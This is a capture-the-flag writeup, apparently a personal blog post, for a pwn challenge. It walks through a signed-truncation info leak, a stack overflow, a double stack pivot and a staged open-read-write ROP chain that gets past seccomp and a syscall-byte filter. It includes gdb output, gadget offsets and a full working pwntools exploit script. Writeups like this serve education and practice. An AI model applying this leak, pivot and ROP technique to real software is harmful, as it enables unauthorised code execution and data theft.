---
title: "Havok's Cosmic Rings: full pwn writeup (ApoorvCTF)"
description: "Signed truncation for the leaks, a double stack pivot, and an open-read-write ROP chain that survives seccomp and a byte filter."
tags: [pwn, binary-exploitation, reverse-engineering, ctf]
cover: /assets/img/havok/cover.png
medium: https://k45w4ra.medium.com/apoorvctf-havoks-cosmic-rings-full-pwn-writeup-c86135b1489a
---
This writeup covers the whole path from first recon to reading the flag. I treat it like a real exploitation workflow instead of jumping straight to the final solve script, because this challenge is much easier to understand once the bug chain and the constraints are clear.

The binary is a 64-bit PIE executable with NX, full RELRO and stack canaries.

There is also a visible `cosmic_release()` function that calls `system("/bin/sh")`, which looks like a classic ret2win target. That is deliberate bait. The real challenge is understanding why that target is not enough, and then building a ROP chain that survives both the input filter and the seccomp policy.

<details class="toc" markdown="1">
<summary>Contents</summary>

* toc
{:toc}

</details>

## Challenge overview

The program flow is:

1. Print the banner.
2. Install seccomp.
3. Run the ring calibration routine twice.
4. Read a "Plasma Signature" into a global buffer.
5. Ask for an "injection key" and overflow a stack buffer.

The binary has symbols, and these are the interesting functions:

- `calibrate_rings`
- `read_plasma_signature`
- `inject_plasma`
- `setup_seccomp`
- `cosmic_release`
- `main`

![Decompiled calibrate_rings: atoi result checked as an int, then cast to a 16-bit value and used as an array index](/assets/img/havok/calibrate-rings.png){: width="708" height="666"}
*`calibrate_rings`*

![Decompiled read_plasma_signature: reads up to 0x100 bytes into the global plasma_sig](/assets/img/havok/read-plasma-signature.png){: width="909" height="282"}
*`read_plasma_signature`*

![Decompiled inject_plasma: reads 0x30 bytes into a 32-byte stack buffer](/assets/img/havok/inject-plasma.png){: width="632" height="466"}
*`inject_plasma`*

![Decompiled setup_seccomp: builds a 10-instruction BPF filter and installs it with prctl](/assets/img/havok/setup-seccomp.png){: width="448" height="605"}
*`setup_seccomp`*

![Decompiled cosmic_release: calls system on /bin/sh](/assets/img/havok/cosmic-release.png){: width="516" height="154"}
*`cosmic_release`*

![Decompiled main: seccomp, two calibration passes, the plasma signature, then the injection](/assets/img/havok/main.png){: width="989" height="616"}
*`main`*

From `checksec`:

![checksec output: Full RELRO, canary found, NX enabled, PIE enabled, not stripped](/assets/img/havok/checksec.png){: width="441" height="271"}
*`checksec`*

So normal shellcode injection is dead on arrival. We need an info leak for PIE and libc, then a ROP chain.

`ldd` shows that the binary links against `libseccomp`, so there is a seccomp policy we have to deal with:

![ldd output listing libseccomp.so.2 and libc.so.6](/assets/img/havok/ldd.png){: width="787" height="134"}
*`ldd`*

## First recon pass

The code above immediately shows three important things:

1. `cosmic_release()` calls `system("/bin/sh")`.
2. `setup_seccomp()` is called before any user-controlled stage.
3. `inject_plasma()` reads 0x30 bytes into a 0x20-byte stack buffer.

That already tells us:

- there is a stack overflow,
- the binary almost certainly expects a ROP solution,
- the obvious `/bin/sh` path is suspicious.

## Vulnerability 1: signed truncation in calibrate_rings

The first bug is in `calibrate_rings`:

![The same decompiled calibrate_rings, where the bounds check uses the truncated 16-bit index](/assets/img/havok/calibrate-rings.png){: width="708" height="666"}
*`calibrate_rings`*

This is the root cause:

1. User input is parsed with `atoi()` into a full `int`.
2. The code only checks that the `int` is non-negative.
3. It then truncates that value into a signed 16-bit `short`.
4. The bounds check is done on the truncated `short`.
5. The final array access sign-extends the `short` again and uses it as an index.

That means large non-negative integers can become small negative `short` values after truncation.

### Why 65534 and 65535 work

These two values are the useful ones:

- `65534 == 0xfffe`, which becomes -2 as a signed short.
- `65535 == 0xffff`, which becomes -1 as a signed short.

The code then does:

```c
slot = short_index + 2;
value = stack_array[slot];
```

So:

- -2 + 2 = 0
- -1 + 2 = 1

The stack layout right before the fake ring values is:

- slot 0: the resolved `puts` address
- slot 1: `main`
- slot 2 and up: the visible `0xc0ffee...` ring values

So the two crafted indices leak:

- 65534 gives us `puts`
- 65535 gives us `main`

That gives us both the libc base and the PIE base.

### Debugging the leak primitive

I verified this in gdb by breaking in `calibrate_rings` after the truncation.

Breakpoint at `calibrate_rings+0x12a`:

```text
int idx = 65534
short idx = -2
0x7fffffffdd90: 0x00007ffff7e0de00  0x00005555555557e0
0x7fffffffdda0: 0xc0ffee0000000001  0xc0ffee0000000002
0x7fffffffddb0: 0xc0ffee0000000003  0xc0ffee0000000004
```

This snapshot is exactly what we want to see:

- the original parsed integer is 65534,
- the truncated short is -2,
- the stack slots right before the ring constants contain the resolved `puts` address and the address of `main`.

So the leak is not guesswork. The stack layout proves it.

## Vulnerability 2: stack overflow in inject_plasma

The second bug is the actual control-flow hijack:

![The same decompiled inject_plasma, where read takes 0x30 bytes into confirm[32]](/assets/img/havok/inject-plasma.png){: width="632" height="466"}
*`inject_plasma`*

This is a classic stack overflow:

- local buffer size: 0x20 (32)
- read size: 0x30 (48)

So the read overwrites:

- 0x20 bytes of local buffer,
- 0x8 bytes of saved `rbp`,
- 0x8 bytes of saved `rip`.

The offset to `rip` is therefore 0x20 + 0x8 = 40 bytes.

This is why the final overflow input is shaped like this:

```python
b"A" * 32 + p64(fake_rbp) + p64(target_rip)
```

We fully control both the saved `rbp` and the saved `rip`.

## The plasma signature stage

Before the overflow, the program reads into a separate global buffer:

![The same decompiled read_plasma_signature, which fills the global plasma_sig buffer](/assets/img/havok/read-plasma-signature.png){: width="909" height="282"}
*`read_plasma_signature`*

This matters a lot:

- the signature is stored in global writable memory,
- the maximum first-stage size is exactly 0x100 bytes,
- this buffer survives until the later overflow.

So we can use the overflow to pivot the stack into that global area and run our ROP chain from there.

## Constraint 1: the signature validator kills raw syscall bytes

The program validates the signature before the overflow is used:

![Decompiled validate_plasma: scans for byte 15 followed by byte 5 and wipes the signature if found](/assets/img/havok/validate-plasma.png){: width="794" height="437"}
*`validate_plasma`*

The relevant `validate_plasma` logic:

```objdump
1260:       0f b6 00                movzx  eax,BYTE PTR [rax]
1263:       3c 0f                   cmp    al,0xf
1265:       75 42                   jne    12a9 <validate_plasma+0x83>
...
1276:       0f b6 04 02             movzx  eax,BYTE PTR [rdx+rax*1]
127a:       3c 05                   cmp    al,0x5
127c:       75 2b                   jne    12a9 <validate_plasma+0x83>
...
1285:       ba 00 02 00 00          mov    edx,0x200
128a:       be 00 00 00 00          mov    esi,0x0
128f:       48 89 c7                mov    rdi,rax
1292:       e8 d9 fd ff ff          call   1070 <memset@plt>
1297:       48 c7 05 be 2f 00 00    mov    QWORD PTR [rip+0x2fbe],0x0        # 4260 <plasma_len>
```

The validator scans `plasma_sig` for the byte sequence `0x0f 0x05`, which is the `syscall` opcode on x86_64.

If it sees that sequence anywhere:

- it clears 0x200 bytes starting at `plasma_sig`,
- it resets `plasma_len` to zero,
- the later injection path aborts.

So raw shellcode containing `syscall` in the first stage is impossible. It also means the first stage must not contain those bytes by accident.

## Constraint 2: seccomp is installed before user control

The next important step is `setup_seccomp()`, which performs:

```c
prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0);
prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog);
```

Decoding the BPF instructions gives this policy:

```c
if (arch != AUDIT_ARCH_X86_64) kill;

nr = syscall_number;

if (nr == execve)   kill;
if (nr == execveat) kill;
if (nr == fork)     kill;
if (nr == clone)    kill;

allow;
```

This explains why `cosmic_release()` is bait.

### Why cosmic_release() is a trap

`cosmic_release()` looks like a perfect ret2win:

```objdump
1200:       48 8d 05 01 0e 00 00    lea    rax,[rip+0xe01]        # 2008 <_IO_stdin_used+0x8>
1207:       48 89 c7                mov    rdi,rax
120a:       e8 41 fe ff ff          call   1050 <system@plt>
```

At first glance, it feels like the challenge wants:

1. a PIE leak,
2. a return into `cosmic_release()`,
3. a shell.

But seccomp breaks that path. Even if you return into `system("/bin/sh")`, libc eventually needs a syscall to spawn the shell, and the filter explicitly blocks process creation. So the intended route is not a shell. It is file I/O.

That is the point where the challenge becomes an ORW (open, read, write) problem:

- open the flag file,
- read it,
- write it back to stdout.

## Exploit strategy

Once the constraints are clear, the plan is straightforward:

1. Leak `puts` from the first calibration pass.
2. Leak `main` from the second calibration pass.
3. Compute the libc and PIE bases.
4. Upload a small first-stage ROP chain into `plasma_sig`.
5. Use the injection-key overflow to pivot into that first stage.
6. Have stage 1 perform a fresh `read()` from stdin into writable memory.
7. Pivot again into stage 2.
8. Use stage 2 to:
   - read `"flag.txt\x00"` from stdin,
   - open the file,
   - read the file contents,
   - write them to stdout.

This avoids:

- raw shellcode,
- the `0x0f 0x05` signature filter,
- reliance on `/bin/sh`,
- reliance on blocked syscalls.

## Building the leak

The solve script uses:

```python
puts_leak = do_leak(65534)
main_leak = do_leak(65535)
```

```python
libc.address = puts_leak - libc.sym["puts"]
pie = main_leak - elf.sym["main"]
```

That is enough to recover both bases reliably, because:

- `puts` comes from libc,
- `main` comes from the PIE binary.

## Choosing the pivot

The writable memory used by the exploit is in `.bss`.

Useful addresses:

- `plasma_sig` at `pie + 0x4060`
- `loader_place` at `pie + 0x4080`
- `stage2_place` at `loader_place + 0x120`

The injection-key overflow uses:

```python
pivot = b"A" * 32 + p64(loader_place) + p64(leave_ret)
```

Why this works:

1. the overflow overwrites the saved `rbp` with `loader_place`,
2. the return address becomes `leave_ret`,
3. `ret` then begins execution from the controlled memory in `.bss`.

This turns the global plasma signature buffer into our first fake stack.

## Stage 1: the bootstrap loader

The only job of stage 1 is to make room for the full chain. It does:

```c
read(0, stage2_place, len(stage2_payload));
pivot_to(stage2_place);
```

In ROP terms, it sets:

- `rdi = 0`
- `rsi = stage2_place`
- `rdx = len(stage2_payload)`
- `rax = 0`
- `syscall`

Then it runs:

- `pop rbp ; ret`
- `leave ; ret`

This moves execution onto the freshly read second-stage data. The tiny bootstrap fits inside the 0x100-byte plasma signature limit.

### Why the +32 pivot matters

The second stage begins with `b"A" * 40`, just like the first.

That padding is there because of how `leave ; ret` consumes the fake stack:

1. `leave` sets `rsp = rbp`,
2. `leave` pops 8 bytes into `rbp`,
3. `ret` pops the next 8 bytes into `rip`.

So setting:

```text
POP_RBP, stage2_place + 32
leave_ret
```

means:

- bytes 32..39 become the new dummy `rbp`,
- bytes 40..47 become the next `rip`,
- execution lands exactly where the real chain begins.

## Stage 2: the real ORW chain

The second stage does four things:

1. Read the file name from stdin into writable memory.
2. Open the file.
3. Read its contents.
4. Write them back to stdout.

In the solve script the logic is:

```python
# read(0, FLAG_STR_ADDR, len(FLAG_STR))
# open(FLAG_STR_ADDR, 0, 0)
# read(3, FLAG_STR_ADDR, 0x100)
# write(1, FLAG_STR_ADDR, 0x100)
```

The file name itself is sent right after the stage 2 payload:

```python
p.send(stage2_payload + FLAG_STR)
```

This works because stdin is a byte stream:

- stage 1 asks for exactly `len(stage2_payload)` bytes, so it consumes only stage 2,
- the remaining `FLAG_STR` bytes stay buffered,
- stage 2 then issues another `read()`,
- that second `read()` consumes the leftover `"flag.txt\x00"` bytes.

This detail is easy to get confused about. One `send()` is not one `read()`. Each `read()` on the target side consumes the next unread bytes, up to the length it asked for.

## Gadget notes

The main gadgets were:

- `pop rdi ; ret`
- `pop rsi ; ret`
- `pop rax ; ret`
- `mov rdx, rax ; ret`
- `pop rbp ; ret`
- `syscall ; ret`
- `leave ; ret`

One subtle bug during development was a bad `pop rax` offset. An earlier value of `0x4015a0` was outside the provided libc and caused crashes. The correct `pop rax ; ret` for this libc is at offset `0xd47d7`.

That bug is worth mentioning because it looks like an exploitation failure at first, but it is just a bad gadget address.

## Full solve script

This is the final working exploit:

```python
from pwn import *

context.binary = elf = ELF('./havok')
libc = ELF('./libc.so.6')
p = process(['./havok_patched'], env={'LD_PRELOAD':'./libc.so.6'})

def do_leak(idx, label=b'A'):
    p.sendlineafter(b'valid: 0', str(idx).encode())
    line = p.recvline_contains(b'Ring-')
    leak = int(line.strip().split(b'0x')[1], 16)
    p.sendlineafter(b'ring reading:', label)
    return leak

# pass 1
p.recvuntil(b'[*] Ring calibration pass 1 of 2:')
puts_leak = do_leak(65534)

# pass 2
p.recvuntil(b'[*] Ring calibration pass 2 of 2:')
main_leak = do_leak(65535)

libc.address = puts_leak - libc.sym['puts']
pie = main_leak - elf.sym['main']
binsh = pie + 0x2008

ret = pie + 0x000000000000101a
leave_ret = pie + 0x1657
loader_place = pie + 0x4080
stage2_place = loader_place + 0x120

FLAG_STR_ADDR = loader_place + 0x100
FLAG_STR = b'flag.txt\x00'

POP_RDI = libc.address + 0x000000000010269a  # pop rdi ; ret
POP_RSI = libc.address + 0x0000000000053887  # pop rsi ; ret
MOV_RDX_RAX = libc.address + 0x0000000000127d87  # mov rdx, rax; ret;
POP_RAX = libc.address + 0x00000000000d47d7  # pop rax ; ret
POP_RBP = libc.address + 0x0000000000025785  # pop rbp ; ret
SYSCALL = libc.address + 0x0000000000093916  # syscall

log.info(f'puts leak  = {hex(puts_leak)}')
log.info(f'main leak  = {hex(main_leak)}')
log.info(f'libc base  = {hex(libc.address)}')
log.info(f'pie base   = {hex(pie)}')
log.info(f'/bin/sh    = {hex(binsh)}')
log.info(f'ret        = {hex(ret)}')
log.info(f'pop rax    = {hex(POP_RAX)}')
log.info(f'leave      = {hex(leave_ret)}')

stage2_payload = flat(
    b'A' * 40,
    ret,
    POP_RDI,
    0,
    POP_RSI,
    FLAG_STR_ADDR,
    POP_RAX,
    len(FLAG_STR),
    MOV_RDX_RAX,
    POP_RAX,
    0,
    SYSCALL,
    # === open syscall ===
    POP_RDI,
    FLAG_STR_ADDR,
    POP_RSI,
    0,
    POP_RAX,
    0,
    MOV_RDX_RAX,
    POP_RAX,
    2,
    SYSCALL,
    # === READ File ===
    POP_RDI,
    3,
    POP_RSI,
    FLAG_STR_ADDR,
    POP_RAX,
    0x100,
    MOV_RDX_RAX,
    POP_RAX,
    0,
    SYSCALL,
    # === WRITE File ===
    POP_RDI,
    1,
    POP_RSI,
    FLAG_STR_ADDR,
    POP_RAX,
    0x100,
    MOV_RDX_RAX,
    POP_RAX,
    1,
    SYSCALL,
)
loader = flat(
    b'A' * 40,
    ret,
    POP_RDI,
    0,
    POP_RSI,
    stage2_place,
    POP_RAX,
    len(stage2_payload),
    MOV_RDX_RAX,
    POP_RAX,
    0,
    SYSCALL,
    POP_RBP,
    stage2_place + 32,
    leave_ret,
)

raw_input()

p.sendafter(b'(up to 256 bytes):\n', loader)

pivot = b'A' * 32 + p64(loader_place) + p64(leave_ret)
p.sendafter(b'Confirm injection key:\n', pivot)

p.send(stage2_payload + FLAG_STR)

p.interactive()
```

## Common debugging pitfalls

There were several easy ways to go wrong while debugging this binary.

### 1. Static file input is misleading

The program uses raw `read()`, not line-buffered input helpers.

If you feed a full prebuilt input file to the binary under gdb, a single `read()` may consume several logical lines at once. This can make later prompts look broken even though the exploit is fine. For this challenge, interactive tools like `sendlineafter()` are much more trustworthy than replaying a flat file.

### 2. The first stage is hard-capped at 256 bytes

If your initial ROP chain is larger than 0x100 bytes, it is no longer a single-stage solution. The extra bytes are not magically appended to `plasma_sig`. They stay in stdin and are only consumed by later `read()` calls, because each call consumes only as many bytes as it asked for.

So a chain larger than 0x100 bytes cannot exist as a single first-stage payload here, unless it is redesigned and compressed to fit.

### 3. The validator only scans the signature stage

The `0x0f 0x05` filter matters for the first stage only. That is another reason staging helps: stage 2 is read after validation, so it does not need to pass that filter.

### 4. cosmic_release() is not the win condition

If you treat the challenge like a basic ret2win, you miss the real design. The shell path is intentionally attractive but blocked by seccomp in practice. The robust solution is ORW.

## Final thoughts

The cleanest way to think about this challenge is:

- leak first,
- pivot next,
- then ignore the fake ret2win and solve it as a constrained ORW ROP.

The difficulty is not in finding one huge bug. It is in combining three smaller observations:

1. the calibration logic leaks both libc and PIE through signed truncation,
2. the injection key gives a neat overwrite of saved `rbp` and saved `rip`,
3. the environment is intentionally hostile to shell-style exploitation, because of seccomp and the signature validator.

Once those three pieces click, the final exploit becomes very systematic.
